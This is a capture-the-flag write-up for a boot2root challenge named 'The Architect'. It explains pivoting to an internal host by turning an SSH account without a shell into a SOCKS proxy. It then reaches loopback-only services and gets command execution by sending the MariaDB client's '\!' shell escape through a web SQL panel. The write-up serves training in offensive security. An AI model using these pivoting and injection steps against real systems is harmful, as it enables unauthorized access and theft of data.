# The Architect

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | boot2root |
| Points | 70 (28 solves) |
| Flag | `HLB2026{...}` |

> L'architecte ne se contente pas de visiter le rêve, il modifie la structure.

Mission *Inception*, level 3 (see [Le Rêve Lucide](../le-reve-lucide/) for the map). At this point we're root on the C2 (level 2), and we have a password recovered there: `svc`'s sudo password.

## Finding the next machines

The C2 runs in a Docker network, so as root we could ask Docker's DNS for the names of the next levels:

```bash
getent hosts m3-db m4-dev
```

`m3-db` is level 3, `m4-dev` level 4.

## An SSH account with no shell

That password works for `dbadmin@m3-db`. But logging in ends immediately:

```text
This account is currently not available.
```

That's `nologin`: the account can authenticate but isn't allowed a shell. SSH can do more than open a shell, though, and port forwarding was still allowed:

```bash
ssh -N -D 127.0.0.1:1081 dbadmin@m3-db
```

- `-N` opens the connection without asking for a shell, so `nologin` never runs.
- `-D 1081` turns the connection into a SOCKS proxy: anything we send to port 1081 on the C2 comes out from `m3-db`.

Through the proxy, we scanned `m3-db`'s local ports and found a web panel on `127.0.0.1:3000` and MariaDB on `127.0.0.1:3306`. Both only listen on `m3-db`'s loopback, so they're invisible from outside.

```bash
curl --noproxy '' --socks5-hostname 127.0.0.1:1081 http://127.0.0.1:3000/
```

`--noproxy ''` matters: by default `curl` never uses a proxy for `127.0.0.1`, so without it the request would hit the C2's own loopback instead of `m3-db`'s.

## The MariaDB client's `\!`

The panel takes SQL and runs it with the **MariaDB command-line client**. That client has its own commands besides SQL, and one of them, `\!`, runs a shell command. Sending it as our "query":

```bash
curl --noproxy '' --socks5-hostname 127.0.0.1:1081 \
  -H 'X-Requested-With: XMLHttpRequest' \
  -F 'sql=\! id' \
  http://127.0.0.1:3000/api/run
```

returned the output of `id`: we run commands as `webapp` on `m3-db`. Reading the proof works the same way:

```bash
curl --noproxy '' --socks5-hostname 127.0.0.1:1081 \
  -H 'X-Requested-With: XMLHttpRequest' \
  -F 'sql=\! cat /home/webapp/user.txt' \
  http://127.0.0.1:3000/api/run
```

`user.txt` holds the flag. The architect "changes the structure" of the dream: here the panel meant to send SQL to the database ended up running our system commands. [Kick](../kick/) continues from this access.
